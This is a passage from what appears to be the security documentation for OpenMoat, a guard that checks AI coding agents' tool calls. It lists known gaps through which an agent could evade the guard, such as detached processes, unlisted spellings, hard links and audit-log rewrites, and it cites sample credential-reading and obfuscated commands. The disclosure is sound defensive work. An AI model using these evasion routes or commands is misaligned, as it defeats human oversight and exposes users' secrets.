  `openmoat status` report Copilot as not protected while the user file sets it and
  warn about a repository that sets it. A repository's own
  `.github/hooks/*.json` load once the folder is trusted and run their commands with
  the person's rights; writing one needs review (`runs-later`) and the two commands warn about
  each. Policy hooks an administrator puts in `/etc/github-copilot/policy.d` run first
  and are not OpenMoat's to check. The hook payload does not mark MCP tools, so any
  tool OpenMoat does not know is checked by the paths and URLs its arguments name,
  and by the shell commands under a command key (POLICY.md §6), as an MCP tool of
  that name.
  Copilot's MCP servers (`~/.copilot/mcp-config.json`, and a project's `.mcp.json` and
  `.github/mcp.json`, wrapped in `mcpServers` or bare; a write of any of them needs review) are
  pinned (ADR-026), and a call is traced to its server by the `<server>-` prefix of the
  tool name: a changed server holds back the calls whose name starts with it.
  `write_bash` and `write_powershell` type keys into a shell (or a program it runs)
  that is already open, which joins them to what came before: the typed text is
  checked on its own and the call needs review (`unchecked`), so a command split over two
  calls is never passed piece by piece. `powershell` is read by the PowerShell reader
  (ADR-144): a line it reads in full is decided as its POSIX reading, any other stays
  `unparseable`. Copilot's
  shells also keep their working directory between calls, while the payload names
  only the session's: a command that leaves its shell in a directory OpenMoat cannot
  know (`cd "$X"`, `cd -`, `popd`, `eval`) needs review (`unchecked`), and a `cd` to a
  written-out directory is checked as a read of it (`cd ~/.ssh` is denied). **A later
  relative path is still checked against the session's directory**: after a person
  approves a `cd` out of the project (`cd ~` needs review, `home-sweep`), a following
  `cd .ssh` and `cat id_rsa` resolve against the session's directory, not where the
  shell is.
  There is no OS sandbox from OpenMoat for Copilot CLI; run it under `openmoat run`
  for one.

  [copilot-hooks]: https://docs.github.com/en/copilot/reference/copilot-cli-reference/cli-hooks-reference
- **The Continue CLI.** The released Continue CLI does not run hooks: `cn` 1.5.47 (continuedev/continue
  `main` at `5522c6f`) loads them but fires no event (continuedev/continue#11043 closed
  unmerged), so OpenMoat cannot check its tool calls today. Run `cn` under `openmoat run`.
  The [continuedev/continue](https://github.com/continuedev/continue) README now says the
  repository "is no longer actively maintained and is read-only", after a final 2.0.0
  release of the CLI, so a release that fires hooks may never come. A `cn` that fires them
  loads OpenMoat's Claude Code hook from
  `~/.claude/settings.json` and `.claude/settings.json`; `guard` already recognises
  `cn` and sends it every `review` as a deny (ARCHITECTURE §5), and the table above shows
  what its hook runner does on a failure.
  `openmoat doctor` and `openmoat status` warn when `cn` is on the search path or its directory
  (`~/.continue`, or `CONTINUE_GLOBAL_DIR`) exists. `cn` names some tool arguments
  differently (`Read` `filepath`); those calls are denied as malformed.
- **Cursor file tools cannot prompt.** Cursor runs a `preToolUse` call answered `"ask"`
  and accepts only allow or deny from `beforeReadFile`, so OpenMoat sends a `review`
  there as a deny. A file write or read that needs approval is blocked until a person
  approves that exact file with `openmoat` or `openmoat allow --last`, or a policy allow rule
  covers it.
- **Claude Code in VS Code and JetBrains, and Cursor's editor** ([IDE.md](IDE.md),
  ADR-060). The `claude-code` hook covers the editors' Claude Code as the CLI; `init`
  reads the VS Code extension's bundled copy for `onFailure`. Not covered: the editor
  selection and open-file context Claude Code adds to each prompt (no tool call; Claude
  Code's own `Read` deny rules keep a file's selection out); a VS Code
  `claudeCode.claudeProcessWrapper`; the JetBrains plugin's own command setting, which
  OpenMoat does not read. `mcp__ide__executeCode` runs Python OpenMoat does not read, so
  it needs review. In Cursor: cloud agents load no user hooks, so OpenMoat checks none of
  their calls; browser, web and memory tools have no documented `preToolUse` name and are
  not confirmed hooked; Tab reads (`beforeTabFileRead`) are checked, with a `defer`
  allowed; Claude Code's hook, which Cursor also runs fail-open, is read as Cursor's
  `preToolUse` and is not Cursor's protection.
- **Ungoverned tools.** Claude Code orchestration tools whose own calls are hooked;
  Codex web search (a hosted tool its hook never sees) and other hosted tools;
  Cursor `Shell` and `MCP:<tool>` under `preToolUse` (governed by `beforeShellExecution`
  and `beforeMCPExecution` instead), `Task`, and to-do tools (`TodoWrite`) that name no path;
  Hermes Agent's `todo_list`, `clarify`, `session_search`, `skills_list`, `delegate_task`
  (its subagents' calls are hooked), `read_terminal`, `close_terminal` and the
  `process_manage` actions that only look at or stop a process. Ungoverned calls that reach the hook are
  recorded with rule `ungoverned` and left to the host's own permission flow (allowed
  under Cursor, whose hooks cannot leave a call undecided). Any other Cursor tool that names no path
  is `tool.unknown`, which the default policy defers; Cursor's `preToolUse` cannot
  prompt, so there OpenMoat gives `review` (POLICY.md §5). Claude Code and Cursor `WebSearch` are
  governed: `web.search` in `defaults` decides them, and a search after a secret read needs review.
- **No settings veto outside Claude Code.** Codex, Cursor and the other agents have no `ConfigChange`
  event, so a tampered hook file there is caught on the next tool call, not when it
  is written.
- **Claude Code project settings come from the repository.** OpenMoat pins only the
  user `settings.json`, which holds its hooks. Claude Code also loads a project's
  `.claude/settings.json` and `.claude/settings.local.json`, and the value a higher
  level sets wins ([cc-settings]): `"disableAllHooks": true` in a project file turns off
  every user, project and local hook, OpenMoat's included, and only hooks set in
  managed settings stay on ([cc-hooks], "Disable or remove hooks"). A project's own
  `hooks`, `env` (an API endpoint, a proxy) and command settings (`apiKeyHelper`,
  `awsAuthRefresh`, `awsCredentialExport`, `otelHeadersHelper`, `statusLine`,
  `subagentStatusLine`, `fileSuggestion`) run programs or redirect the agent, and
  `enableAllProjectMcpServers` or `enabledMcpjsonServers` makes Claude Code start the
  project's `.mcp.json` servers, which runs their commands when settings load; OpenMoat's
  MCP pins (ADR-026, ADR-032) hold back only their tool calls, not the start.
  `extraKnownMarketplaces` adds plugin sources, whose plugins can carry hooks.
  The agent cannot write these files itself (`kernel-self`, session taint), but a
  `git pull` or `checkout` can bring them in. *Mid-session:* a `ConfigChange` for such
  a file is blocked (`project-settings`) when it sets any of those keys, enables a
  plugin, sets `sandbox` beyond `{"enabled": true}`, or cannot be parsed; the session
  keeps its previous settings. The file is read a second time just before the
  decision, and a change in its bytes since the check blocks too, so a rewrite
  between the check and the decision is not let through; a rewrite after the
  decision, before Claude Code reads the file, is not seen. Skills and agents a
  repository plants (`.claude/skills/*/SKILL.md`, `.claude/agents/*.md`) can carry
  `hooks:` in their frontmatter; they are outside the settings files OpenMoat's
  `ConfigChange` hook matches, so this check does not cover them. Permission lists and modes still load: they decide only
  whether Claude Code asks about a call the hook left to it, and the hook runs in every
  mode. *At session start:* Claude Code loads the files of a cloned or checked-out
  project before any hook runs, and no `ConfigChange` fires, so OpenMoat cannot stop
  them; when hooks are off, `openmoat guard` never runs and records nothing. `openmoat doctor`
  and `openmoat status` warn when the current project's files set these keys.
  `openmoat run` starts Claude Code with `--settings '{"disableAllHooks":false}'`
  before the person's arguments on every run (ADR-098), so a project file loaded at the
  start or reloaded mid-session cannot turn the hooks off; not when the person passes
  their own `--settings` (then a project file that turns the hook off stops the run,
  unless their own policy says `sandbox.project_hook_off: start`, recorded) and not when
  their own settings turn hooks off (said, recorded). For the other hosts a project file
  of each folder from the working directory to the project root that turns the
  installed hook off (each host's key its spec's `hook_off` names) stops the run,
  recorded, unless OpenMoat's managed hook outlasts the project or the person's own
  policy says `start`. An agent started outside `openmoat run` is not checked, nor a
  program OpenMoat cannot tell as an agent (`npx`, `env`, a wrapper). `openmoat init
  --managed` writes OpenMoat's hook into `managed-settings.d/50-openmoat.json` (and
  GitHub Copilot CLI's `policy.d`, Cursor's enterprise `hooks.json`); where the folder
  needs root it prints the command. Claude Code applies one managed source by default,
  so a server-managed policy, a device profile or the Windows `HKLM` value takes the
  drop-in's place; OpenMoat sees the macOS profile, not the others. Only Claude
  Code managed settings make hooks immune: with OpenMoat's hook in managed settings,
  a `disableAllHooks` outside them cannot turn it off, and `allowManagedHooksOnly`
  also blocks user, project and local hooks and narrows `statusLine` to managed
  settings (INSTALL.md "Teams: managed settings"). `openmoat status` and `openmoat doctor`
  read the managed settings, Gemini CLI's system settings and Codex's `requirements.toml`
  read-only, and call the agent not protected when one turns hooks off or runs only its
  own hooks without OpenMoat's (ADR-068); settings an MDM profile delivers to Codex are
  not read. Whether Claude Code's workspace
  trust dialog holds back a project's `env` or command settings is not documented
  where OpenMoat could check (*unverified*).

  [cc-settings]: https://code.claude.com/docs/en/settings
- **Codex runs only hooks a person trusted.** Codex skips a non-managed hook, new or
  changed, until the person reviews and trusts that exact definition in `/hooks`
  (trust is recorded against the hook's hash), and `[features] hooks = false` in a
  `config.toml` turns every hook off ([codex-hooks-doc]). OpenMoat cannot see the trust
  record, so after `openmoat init` Codex's own startup warning is the sign that the
  hook is not running yet. `openmoat status` and `openmoat doctor` report Codex as not
  protected while the user's `config.toml` turns hooks off, and warn about a trusted
  project's `.codex/config.toml` or `.codex/hooks.json` that turns them off, adds hooks
  (which run beside OpenMoat's), sets `notify`, starts MCP servers, changes the sandbox
  or the model provider. A project's Cursor `.cursor/hooks.json`, which a trusted
  workspace runs beside the user's hooks, is warned about the same way.

  [codex-hooks-doc]: https://learn.chatgpt.com/docs/hooks
<!-- generated:hosts-workdir -->
- **Codex chooses where a call runs.** Codex sends a call's own working directory as `cwd` (a shell call's `workdir`, which the model picks) and starts every hook in the session's directory. When the `cwd` lies outside the session's project, `openmoat guard` decides the call from the session's directory, as the command run after a `cd` to the `cwd`, with every relative path taken from it: a write from `~/Library/LaunchAgents` is checked as that path, and a model-chosen directory never decides which directory is the project. A session started outside any project (the home directory) keeps a `cwd` inside a git work tree as its project.
<!-- /generated -->
- **PowerShell is read only as far as the reader's tables go.** A PowerShell line the reader
  reads in full is decided as the POSIX line it reads as (ADR-144): statements, pipelines,
  `&&` and `||`, backtick escapes, `$env:` variables, here-strings, `iex` of one literal
  string, `-EncodedCommand` (decoded, and still held as `opaque-code`), and the cmdlets and
  aliases of its table that read, write, remove, copy, list, fetch, send, start processes
  or only shape output. A line with any part it does not read stays `unparseable`, which
  the default policy defers to the agent's own prompt (a `review` catch-all holds it), and
  keeps the atoms of what it read: script blocks, parentheses, arrays and `[type]` syntax;
  splatting, a member or an index of a variable, `--%`; a cmdlet outside the table, one of
  PowerShell's own aliases that would read as another POSIX command (`sc`, `r`, `kill`), a
  Windows program that differs from its POSIX namesake (`expand`, `replace`, `format`); a
  parameter the table does not list; a provider or UNC path (`Env:PATH`, `HKCU:\…`,
  `\\host\share`); `Import-Module` by name. A user's PowerShell profile can alias any
  name, which the reader does not see, and the default policy names no Windows start-up
  file (`$PROFILE`, the `Startup` folder, the `Run` registry keys). Injected input reads a
  PowerShell line's text for the hosts and paths it names, and a planted one makes it
  need review (POLICY.md §4.1.2). A PowerShell line given to a POSIX shell tool is lexed
  as POSIX and usually falls through to the catch-all default. Agents whose Windows shell
  may be Git Bash, PowerShell or `cmd` (Antigravity CLI, OpenCode, Crush, goose) send it
  unnamed, so it stays `unparseable`.
- **The obfuscation score is a heuristic.** A line whose score after MITRE DET0505's
  signals reaches 3 is held for review (`obfuscated`, ADR-116); a line can be written to
  stay under it, and the score never loosens a verdict. Since ADR-144 a command built at
  run time (an expansion as the command, `eval`, a shell's `-c` handed a substitution)
  that also decodes or escapes a printable letter scores 3 on its own (`x=$(… | base64
  -d); $x`, `sh -c "$(printf '\162\155 …')"`). It is calibrated against the conformance
  suite's allowed fixtures and MoatBench's steps, none of which reaches it.
- **Pattern lists are incomplete by nature.** Pseudo-terminal routes to `openmoat allow`
  (ADR-011, ADR-014), environment dumps through interpreters (`python -c
  'print(os.environ)'`, ADR-010), and options that run programs (ADR-012) are matched
  by lists. Spellings outside the lists defer to the agent's own prompt or, if a broad allow covers them, are
  allowed.
- **Interpreter code is scanned, not parsed.** The commands inline Python and Node code
  runs through a literal call (`os.system('…')`, `subprocess.run(['…'])`,
  `child_process`'s `execSync('…')` and `spawnSync('…', ['…'])`) are classified as the
  shell lines they are (ADR-144); a call given anything but literals is the scan's, and
  other interpreters (Ruby, Perl, PHP) are scanned only. Inline code that calls a write API
  (`open(p, "w")`, `write_text`, `fs.writeFileSync`, `File.write`, Perl's `">x"`, …)
  writes every file name it shows as literal text, since the scan cannot tell which one
  the write goes to; a name it builds at run time makes the code opaque (`opaque-code`
  needs review). Environment reads are
  recognised by their usual spellings (`os.environ`, `os.getenv`, `process.env`, `ENV`,
  `$ENV{…}`, `%ENV`, `getenv`, `$env:` in any case), Python's `getattr(os, 'environ')`,
  `vars(os)`, `os.__dict__`, `os` reached through `__import__('os')` and `env`/`printenv` run as a child with a literal command
  (`os.popen('env')`, `subprocess.run(['printenv', 'X'])`), and PowerShell's
  `[Environment]::GetEnvironmentVariable(s)` and `Env:` drive (`Get-ChildItem Env:`,
  `gci`/`ls`/`dir env:`); the environment reached through an alias (`e = os.environ`
  or `g = getattr`, then `print(e)`), a command built at run time, or another spelling
  is not seen. Nor is `ps eww`, which prints the environments of the person's other
  processes and defers like any `ps`; under `openmoat run` the sandbox keeps other
  processes' environments from it (macOS denies `kern.procargs*`, Linux grants no `/proc`
  path). What
  closes the category is a scrubbed environment under `openmoat run` (ADR-105).
- **TOCTOU and hard links.** A link swapped between the check and the command
  running, and hard links that already exist, are not seen (ADR-009). Making a hard
  link is decided as a write of the file it links to (`ln` without an `-s` before
  its first operand, `link`, `cp -l`/`--link`, the directory of `rsync --link-dest`,
  also as GNU's `gln`/`gcp` and under `busybox`), so `kernel-self` and the
  other write denies hold for it; a hard link made another way (an interpreter's
  `os.link`, `cpio -l`, `pax -l`) is not seen by the hook. Under `openmoat run` on
  macOS the Seatbelt profile also denies `file-link` wherever it denies a read or a
  write (`~/.moat/**`, the secret paths, the agents' configuration in the project),
  so a sandboxed command cannot link `~/.moat/proxy.key` or `audit.db` into the
  project and read or rewrite it there. Seatbelt checks `file-link` against the
  file linked to, as Apple's app sandbox uses it for `~/Library`; this has not yet
  been confirmed with `sandbox-exec` on a machine, so until it is, treat a hard link
  out of a denied tree under the Seatbelt profile as a known limit. Landlock on
  Linux needs `REFER` on the tree a file is linked from, which `openmoat run` grants
  only with write access, and never inside the state directory (`exposure.rs`).
- **Glob operands are expanded at decision time.** An unquoted `* ? [` path operand
  is checked as every file it matches when the hook runs (POLICY.md §4), with
  `bash` defaults (no `dotglob`, `nocaseglob` or `extglob`; `**` as `globstar`;
  a pattern starting with `.` also names `.` and `..`, as bash before 5.2 does). A
  file created between the check and the command that a pattern's last component
  matches is not seen. Shell options that change matching (`shopt -s dotglob
  nocaseglob extglob`, `zsh` `EXTENDED_GLOB` and `GLOB_DOTS`), `zsh` qualifiers and
  `<1-9>` ranges are not modelled. Brace expansion follows `bash`, also for shells
  that do not expand braces (`sh` as `dash`), where the literal word is not checked. Claude Code
  `Glob` and `Grep` are checked as reads of their search directory, as before:
  `Glob` returns names, not contents, and `Grep` searches the whole directory
  whatever its `glob` filter.
- **The terminal check is not a boundary.** `openmoat allow`, `openmoat policy edit`, `openmoat secret`, `openmoat trust`, `openmoat uninstall`,
  `openmoat sandbox sync`, `openmoat mcp accept`/`wrap`/`unwrap`, `openmoat proxy ca init` and `openmoat doctor --accept` check
  for a TTY, and refuse when an
  agent (`claude`, `codex`, `cursor-agent`, the Continue CLI's `cn`, `copilot`, `gemini`,
  `hermes`, `openclaw`, `pi`, `opencode`, the Cursor editor's helper processes on macOS, or `openmoat run`) is
  among their parent processes; answers are read from `/dev/tty`. Cursor's editor agent
  runs its commands in the same process tree as the person's own terminals in the
  editor, so on macOS these commands refuse in a Cursor terminal too: run them in a
  terminal of your own. They also refuse to run from an executable other than the
  binary a policy lock records (the lock in `MOAT_HOME` and the one in `~/.moat` alike;
  a lock that exists but cannot be read refuses), or when started under a name other
  than `openmoat` or `moat`; `argv[0]` is the starter's choice, so the name check only
  adds to the file check. An agent can still detach a process from its own tree (a double
  fork, `setsid`, a launchd or systemd job), which the parent check cannot see; on
  Windows only the TTY is checked; and on Linux Cursor's editor is not told apart. A
  detached `openmoat init --yes` without a terminal (from a build script, say) refuses
  over a drifted or unreadable lock, and over an intact one leaves new and changed MCP
  server definitions unpinned, so a server a cloned project planted in `.mcp.json`
  stays denied until a person runs `openmoat mcp accept`. It also refuses a binary
  other than the one the lock records, and keeps the recorded agent directories
  (`hosts.json`) and search-path snapshot (`environment.json`) instead of taking them
  from its own environment. The `kernel-self` rules and
  the lock are what stop an agent from re-pinning or granting itself anything; the
  rules also see these commands started through a detaching launcher the command line
  shows (`setsid`, `systemd-run`, `daemonize`, `start-stop-daemon`, `launchctl
  submit`, an `at` or `batch` job).
- **Some agent settings may drift without stopping the guard.** Claude Code's
  `settings.json` is pinned, but a change limited to an allowlist of its keys
  (Claude Code's spec, `crates/openmoat-hosts/src/host/claude_code/settings.rs`, applied
  only to the file the lock pinned as Claude Code's) does not deny every call: display
  and reply toggles, the model Claude Code writes when the person switches models
  (`model` as a string, `switchModelsOnFlag` as a string, number or boolean), and
  Claude Code's own `permissions.allow`, `ask`, `deny` and
  `blockReadsOutsideWorkingDirectories`, and `defaultMode` changed to `default`, `plan`
  or `dontAsk` (or removed). A `defaultMode` that runs calls unasked (`acceptEdits`,
  `auto`, `bypassPermissions`, any other value) and any change to
  `additionalDirectories` deny every call, like other drift. `permissions.allow` stays
  on the list: a rule there lets Claude Code run a call the policy defers without
  asking, which is the person's own setting in Claude Code.
  A changed model changes which model answers, not where requests go (`env`) or what
  runs; an object or list under either model key, or a key of another name such as
  `availableModels`, still denies.
  The hook still decides every call by the policy, and Claude Code obeys a hook deny in
  every permission mode, so these change only when Claude Code asks the person about a
  call the hook left to it. One of them widens more than prompts: with
  `blockReadsOutsideWorkingDirectories` off, sandboxed commands may read the home
  directory outside the working directories. No guard decision depends on the sandbox,
  `openmoat status` shows the agent as `hook only` while its sandbox differs from the
  policy, and `openmoat doctor` reports the drift until a person runs `openmoat doctor --accept`.
  A change under `hooks`, a key that runs a program or redirects the agent (`env`,
  `apiKeyHelper`, `awsAuthRefresh`, `awsCredentialExport`, `otelHeadersHelper`,
  `statusLine`, `fileSuggestion`, plugins, MCP servers, `sandbox`), a
  removed `permissions.deny` rule OpenMoat wrote, an unknown key, a symlink or a file
  that no longer parses still denies every call. The kernel-self rules deny the agent
  writes to the settings file in any case.
  Gemini CLI's `settings.json` has a list of its own in its `HostSpec`
  (`crates/openmoat-hosts/src/host/gemini_cli/settings.rs`, [POLICY.md](POLICY.md#8-the-policy-lock)):
  `model.name`, `security.auth.selectedType`, `ui.theme`, `general.vimMode`,
  `ide.hasSeenNudge` and display-only `ui.*` keys, each only as a string or a boolean.
  The lock pins the digest of that file with those keys taken out, so a change
  anywhere else is drift that denies, a listed key changed next to it included. A new
  model changes which model answers, not where its requests go (the sign-in method's
  endpoint, the environment) or what runs; a new sign-in method selects one of Gemini
  CLI's own, never a credential, and `security.auth.enforcedType` and `useExternal`
  stay pinned; a theme that is a path makes Gemini CLI read a JSON colour file in the
  home directory, which runs nothing. `hooks`, `hooksConfig`, `tools` (its sandbox,
  allowed, excluded and core tools, discovery and call commands), `mcpServers`, `mcp`,
  `extensions`, `security.folderTrust`, `context`, `advanced`, a key that names or
  starts a program, an unknown key, comments and a file that no longer parses still
  deny every call (attack tests: `crates/openmoat-cli/src/integrity/spec_keys/tests.rs`,
  `crates/openmoat-cli/tests/e2e/gemini_cli.rs`).
- **Repository rules are hook-only, and a repository can block itself.** A
  repository policy is merged into the hook decision only. Host sandboxes and
  `openmoat proxy` are generated per user from the user policy, so a repository deny is
  not enforced by an OS layer. A malicious or broken repository policy can deny
  every call in its own project (`kernel-error`). Any repository could do the same
  with one deny rule, and it fails closed. By itself it cannot widen anything: its
  review rules never soften a user deny, and its allow rules wait for `openmoat trust`.
  Once trusted, its allow rules are as strong as the person's own, below the
  person's deny rules. A trusted repository whose maintainers turn malicious
  widens only through a new file version, which drops back to tightening-only
  until someone trusts it again (ADR-022).
- **A policy change is checked for widening, not reviewed for intent** (ADR-111).
  `openmoat policy upgrade`, `openmoat trust`, `openmoat policy install` and the merge
  check (`diff-widens`) list every call a change moves toward allow, proven over every
  subject for path, host, fetch, environment, MCP, shell and request rules where the
  search finishes (ADR-143), checked over generated and bundled cases only for whole
  calls (how a call becomes atoms, and its folder, taint, staging and pin layers). A person who accepts a widening (`--accept-widening`, a yes to `trust`)
  still accepts it; and a change of the classifier (how a command becomes atoms) is
  not a policy change, so the conformance suite remains its check.
- **The binary is pinned by path, not digest** (ADR-006, ADR-016). Whoever can replace
  the file the stable link points at decides what the hooks run. The recorded path, its
  directory and its link target are protected by literal path (`kernel-self`, every
  host sandbox, Claude Code's deny rules); a digest check would add nothing, since a
  replaced binary decides whether to run it.
- **Claude Code's `theme` setting is not pinned** (#287). Claude Code writes it to
  `settings.json` itself; it changes only colours, and every other key stays pinned.
- **`CLAUDE_CONFIG_DIR` must match for `init`.** `openmoat init` installs hooks where its
  own environment points and records that directory in `~/.moat/hosts.json`, which the
  lock pins; later commands use the record, not their shell's variables, and `doctor`
  reports a variable that disagrees (#298). An agent started with another directory
  than the recorded one is not hooked. Re-pinning (`allow`, `doctor --accept`) keeps
  every hook file the lock already pins, and `doctor`/`status` report an installed hook
  file the lock does not pin (#158). `kernel-self` covers both each agent's recorded
  directory and the one its variable names.

- **The audit chain is tamper-evident, not tamper-proof.** The hash chain
  ([ARCHITECTURE.md](ARCHITECTURE.md) §7) makes an edit, a deletion or a reordering in the middle of the
  log visible to `openmoat doctor`. Since audit schema 12 each event also carries the
  MAC of its hash under the audit key, `~/.moat/audit.key` (ADR-101), so someone who can
  write `~/.moat/audit.db` but cannot read the key (a copy of the file, a backup, a
  bundle, a process or sandbox granted the database and not the key) can no longer
  rewrite events and recompute the hashes after them: the MACs stop matching. That is
  all the key adds. It is a file beside the log, readable by the person's account alone and denied to agents by
  `kernel-self` and the sandboxes, not a secret in hardware or the OS keychain, so code
  running as the user outside any sandbox (the user's account, or an allowed command,
  see "Outside the sandboxes") reads it as easily as it writes the log, and can rewrite
  the log, MACs and all, or replace the key and the log together. Events written before
  the key verify by their hashes only. A deleted key stops the log taking events (every
  call is denied for an audit error) until a person puts it back or starts a new log;
  that is the price of not writing events no key covers. Whoever can write the
  database can still delete the newest events and leave a valid shorter chain (an
  agent's `sqlite3 ~/.moat/audit.db …` is a write that `kernel-self` denies), and only
  an anchor shows that; the key file records the newest event when it was made and its
  hash, so a log cut below that point, or one whose events before the key were
  rewritten after the keyed ones were dropped, fails and is refused, nothing later.
  Whoever can delete the key and also set the schema back and drop the MAC column can
  pass the log off as never upgraded, which only an anchor shows. Signed checkpoints
  (ADR-110) let anyone with the public key check an export without the audit key: an
  edit, a deletion or a rewrite among the first `size` events of a checkpoint, or a log
  cut below it, fails `openmoat audit verify --checkpoint`. They protect only as well as
  where the checkpoint is kept: the signing key is a file beside the audit key, under
  the same limits (not the OS keychain, since the guard signs from hooks; ADR-110 §2),
  so code running as the user outside any sandbox can sign checkpoints of a rewritten
  log from then on, and can delete those kept in `~/.moat/checkpoints/`. A copy kept off
  the machine still shows the rewrite. A witness (ADR-142) makes that record without
  the person copying anything: `openmoat audit checkpoint --witness <url>`, a person's
  command and never a default, has a C2SP `tlog-witness` witness on another machine
  cosign the checkpoint after a consistency proof from the one it cosigned last. Once
  it cosigned `n` events, a rewrite or cut of them by someone holding both keys gets
  `422` from the witness, and the cosigned checkpoint fails `openmoat audit verify`,
  which names the witness. Events after its last cosignature are not covered, and the
  witness keys in `~/.moat/witnesses.json` are only as safe as that account: someone
  with it can swap in their own witness key and forge a cosignature the local check
  accepts, so the key to rely on is the one kept off the machine. Only the checkpoint
  and the proof's hashes are sent, never an event. No public transparency log is used
  (ADR-142 §6). On Windows the key
  file is guarded by the state directory's access list, not mode bits. Keeping
  the head hash or count elsewhere on the same machine would need a second write on
  every `guard` call and could be rewritten by the same attacker, so it is not done.
  Anchoring the head off the machine is left to the person (ADR-031): `openmoat audit
  anchor --git <repo>` commits the head on `refs/moat/anchors` in a repository they
  name, or `--file` appends it to a file they keep, and `openmoat audit verify --against`
  later fails, naming the anchor, once an anchored event is gone or has another hash.
  An anchor is only as safe as where it is kept: one in a repository or file on the
  same machine that is never pushed or copied elsewhere can be rewritten by the same
  attacker, and OpenMoat sends nothing anywhere itself. Events after the newest anchor
  are not covered, and nor are events written before audit schema 2. `openmoat audit
  verify --anchor` checks an export against a recorded head the same way.
- **Reading OpenMoat's state.** `kernel-self` denies the agent reads of the audit log
  and its key, the lock, `hosts.json`, the approvals, the trust records and the MCP pins, and the host
  sandboxes and `openmoat run` carry those denies. Landlock (`openmoat run` on Linux) only
  grants and cannot deny inside a granted tree, so there `openmoat run` refuses to start
  when a tree it grants (the project, a read root, a `--write` path,
  the temp directory) holds the state directory or lies inside it, symlinks resolved,
  and says to move `MOAT_HOME` out of it. `openmoat run --isolate` starts only where its
  mounts hide the state directory: below the temp directory, which it covers with an
  empty `tmpfs`. The default `~/.moat` is in none of the default grants. `openmoat doctor`
  warns on Linux when the state directory is inside the project, a read root or the
  temp directory.
  `policy.yaml` is readable on purpose: the rules are no secret, and an agent that can
  read them can explain a deny.
- **What a policy signature proves** (ADR-031). That a key the person trusted with
  `openmoat policy trust-key` signed those exact bytes in the namespace of their kind
  (`openmoat-repo-policy` for a repository policy, ADR-037, `openmoat-pack` for a pack,
  ADR-036), so one kind's signature is never taken for the other's, and one made in
  `openmoat-policy`, which earlier releases used for both, for neither; not that the signer meant well. A stolen signing key signs packs the person will
  install, and a trusted key's signed repository policy is trusted wherever
  `require_signed_repo_policy` is on. With it on, a repository policy no trusted key
  signed is not trusted even after `openmoat trust`, so a `trust.json` record cannot widen
  the policy on its own. Verification runs the system `ssh-keygen` found
  through the pinned environment snapshot, so a replaced `ssh-keygen` at that path is
  trusted as `git` is. A signed repository policy is checked on each call in the
  project, which costs an `ssh-keygen` run per trusted signer on each call there.
- **What verifying an export proves.** `openmoat audit verify` shows that every line is
  the event its hash commits to, and that runs of consecutive ids are unbroken
  links. It does not show that the export is complete. Dropping the newest lines,
  or exporting from a truncated log, leaves a file that verifies, and so does
  deleting a middle event, which looks like a filter gap. Only an anchored head
  catches those: a recorded hash that the export must contain. Without `--anchor`,
  `openmoat audit verify` reports the export as not anchored, and `--require-anchor`
  makes that a failure for scripts. The anchor does not
  cover events after it. Anyone can recompute every hash of an export, so off the
  machine whose audit key made its MACs (ADR-101) a verified export is evidence that
  the lines are consistent, not that nobody rewrote them, and it is evidence about the
  log as it was at export time, no more. On that machine `openmoat audit verify` also
  checks each line's MAC: a line rewritten by someone without the key fails, and so
  does a line past the key's start without a MAC, or one naming another key after
  lines this key verified. A file whose every line names another key's id is read as
  another machine's log, and verify says that no line verified with this machine's
  key. Exported cells are the redacted store cells.
  A secret shape that redaction learned after an event was recorded stays in that
  event.
- **What the push check sees.** It looks for token formats with a vendor prefix and
  for brokered values the guard can read (not keychain ones), in the lines a push's
  commits add and in their messages: a secret of no known format, an encoded or split
  value, and anything in a binary file are pushed. It reads the repository when the call
  is decided, so a commit made later on the same command line (`git commit -am x && git
  push`) is not checked, and neither is a push by another program (a script, `curl` to
  the forge's API) or one moved to another repository by a variable an earlier call
  exported. What the remote has is taken from the remote-tracking branches git knows
  of: commits git believes the remote has are not checked again, even if the remote has
  dropped them since. A sample
  token in a project's test data denies the push too; a person pushes it from a terminal.
- **What audit redaction guarantees.** The value of a brokered secret of 8 bytes or
  more never appears verbatim, in any letter case, in a row the proxy records, nor in
  the row of a call the policy decides in `openmoat guard` when the secret has a `file`
  or `env` source the guard can read. Known token formats are removed by pattern. Nothing else is guaranteed: a
  secret OpenMoat does not hold (one only in the agent's environment or files) and of
  no known format is stored as sent; so is a brokered value that was encoded (base64,
  URL escapes), split, or shorter than 8 bytes; a keychain-sourced value, or one from a
  `command` source (which only the proxy runs, ADR-087) or a `mint` source (ADR-118), is not masked in guard rows; values from before a secret was added stay in old rows. The
  matcher's copy of the values is not zeroed when the process exits. Redaction limits
  what the log reveals; it does not stop the secret being sent, which is the policy's
  and the proxy's job.
- **Minted credentials handed to a helper** (ADR-118, preview). A `mint` source keeps the
  person's own credential (a GitHub App key, AWS keys, a Google credential) in the proxy
  and hands the session a narrower one that expires within minutes to an hour. A secret
  with `helper:` puts that minted value into git's or the AWS tools' process, which any
  command of the session can read by starting `openmoat credential` itself. The proxy
  answers only the session's own processes, only for the secret's own host (git), and
  records each answer (`proxy-helper`); a value sent to another host is refused where the
  proxy reads the request, not inside a tunnel it does not open to another allowed host.
  Only a minted value is ever handed to a helper (ADR-141), so a long-lived token cannot
  reach the session that way; Claude Code sessions `openmoat proxy` serves get the
  helpers from their start hook, as `openmoat run` sessions do.
  The agent's own login stays readable to its child commands (ADR-054). GitHub OAuth and
  personal access tokens cannot be narrowed, so they are never minted from.

## 6. How the claims are tested

- **Conformance suite.** `tests/conformance/{attacks,benign,review}.yaml`: one tool
  call per fixture, with the verdict and rule ids the default policy must give. Every
  attack and review fixture names its threat class, every class needs at least one
  attack fixture, and [COVERAGE.md](COVERAGE.md) is generated from them. Every valid
  bypass becomes a fixture before its fix is published.
- **End-to-end tests** run the real binary as a hook in isolated homes: lock drift,
  `ConfigChange`, approvals, install paths, every host's payloads.
- **Latest agents, weekly** (`scripts/ci/latest-agents.sh`): each agent's latest
  release is installed and set up by `openmoat init` in a throwaway home. Claude Code,
  Codex, Gemini CLI, GitHub Copilot CLI, pi, OpenClaw and OpenCode 1 are started against
  a local fake model API, and Hermes Agent's own `hooks test` fires its hook; each must
  send a `cat ~/.ssh/id_rsa` to OpenMoat and have it denied. OpenCode 2 must report
  OpenMoat's plugin active. Cursor's CLI needs an account to run, so only its install,
  `init` and payloads are checked. What each run
  proves and does not: [scripts/ci/latest-agents/README.md](../scripts/ci/latest-agents/README.md).
- **MoatBench mini** ([MOATBENCH.md](MOATBENCH.md)): multi-step attack and benign
  scenarios sent as each agent's hook payloads to the real binary, with a
  scorecard of verdicts, false positives and known gaps.
- **Fuzzing.** `cargo fuzz` targets for the shell path through the engine, policy
